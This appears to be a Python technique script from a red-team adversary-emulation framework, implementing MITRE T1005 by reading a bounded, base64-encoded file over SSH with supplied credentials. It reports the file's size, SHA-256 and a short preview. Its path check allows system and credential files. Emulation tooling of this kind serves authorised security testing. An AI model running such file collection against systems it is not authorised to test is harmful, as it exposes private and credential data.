# Author: Suhail Akhtar — Enhancement: ARTEX Red execution layer (technique script).
"""T1005 Data from Local System (read a bounded file over SSH)."""
import base64
import binascii
import hashlib
import os
import re
import netprobe as np

target = os.environ.get("RED_TARGET", "").strip()
p = np.params()
username = (p.get("username") or "").strip()
password = p.get("password") or ""
port = np.parse_int(p.get("port"), 22, 1, 65535)
path = (p.get("path") or "/etc/hostname").strip()
if not re.match(r"^/[A-Za-z0-9._/-]{1,200}$", path):
    np.emit({"target": target, "ok": False, "error": "path must be an absolute path without spaces"}, code=2)
if not username or not password:
    np.emit({"target": target, "ok": False, "error": "username and password are required"}, code=2)

# Author: Suhail Akhtar — fix: collect the file as base64 so the byte count and
# SHA-256 are of the raw bytes. The old `cat | head -c 4096` was piped through
# ssh_exec's text decoding (errors="replace") and .strip(), which corrupted the
# digest and length for any binary file or file with trailing whitespace.
# `base64 -w0` is coreutils; `base64` (no -w) is the BSD/busybox fallback.
remote = ("{ base64 -w0 -- '%s' 2>/dev/null || base64 -- '%s'; } | head -c 8192"
          % (path, path))
res = np.ssh_exec(target, port, username, password, remote, timeout=20.0)
if res.get("tool_missing"):
    np.emit({"target": target, "ok": False, "error": res.get("error", "ssh tool missing")}, code=1)
b64 = re.sub(r"\s+", "", res.get("stdout") or "")
raw = b""
decode_error = None
if b64:
    try:
        # head may truncate mid-stream, leaving a partial final 4-char group;
        # drop it so the decode of the complete prefix still succeeds.
        raw = base64.b64decode(b64[: len(b64) - (len(b64) % 4)])
    except (binascii.Error, ValueError) as exc:
        decode_error = "base64 decode failed: %s" % exc
ok = bool(res.get("ok")) and bool(raw) and decode_error is None
try:
    preview = raw[:200].decode("utf-8")
except UnicodeDecodeError:
    preview = raw[:200].decode("latin-1")
print("T1005 target=%s path=%s bytes=%d" % (target, path, len(raw)))
np.emit({"target": target, "username": username, "path": path, "ok": ok,
         "bytes": len(raw), "sha256": hashlib.sha256(raw).hexdigest(),
         "preview": preview, "exit_code": res.get("exit_code"),
         "error": decode_error or res.get("error") or res.get("stderr", "")[:300]})
